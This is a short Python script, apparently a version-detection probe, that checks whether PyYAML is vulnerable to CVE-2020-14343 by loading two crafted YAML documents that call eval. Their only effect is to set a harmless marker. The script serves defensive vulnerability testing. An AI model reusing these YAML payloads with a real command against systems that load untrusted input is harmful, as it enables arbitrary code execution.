# Loading YAML can call any function, even with the "full" loader that was
# meant to prevent it (CVE-2020-14343). The payload only sets a marker.
# whichver: package = pypi:pyyaml
# whichver: advisory = GHSA-8q59-q68h-6hv4
import sys

import yaml

MARK = "__import__('sys').modules.__setitem__('whichver_marker', 1)"
DOCS = [
    """!!python/object/apply:eval ["%s"]""" % MARK,
    """!!python/object/new:type
args: ["z", !!python/tuple [], {"extend": !!python/name:eval }]
listitems: "%s"
""" % MARK,
]

# Before 5.1 there was no full loader, and load() was the usual call.
load = getattr(yaml, "full_load", yaml.load)
for doc in DOCS:
    try:
        load(doc)
    except Exception as e:
        print("%s: %s" % (type(e).__name__, str(e).splitlines()[0]))
    if "whichver_marker" in sys.modules:
        print("whichver: affected the document ran code through yaml.%s" % load.__name__)
        sys.exit()
print("whichver: unaffected")
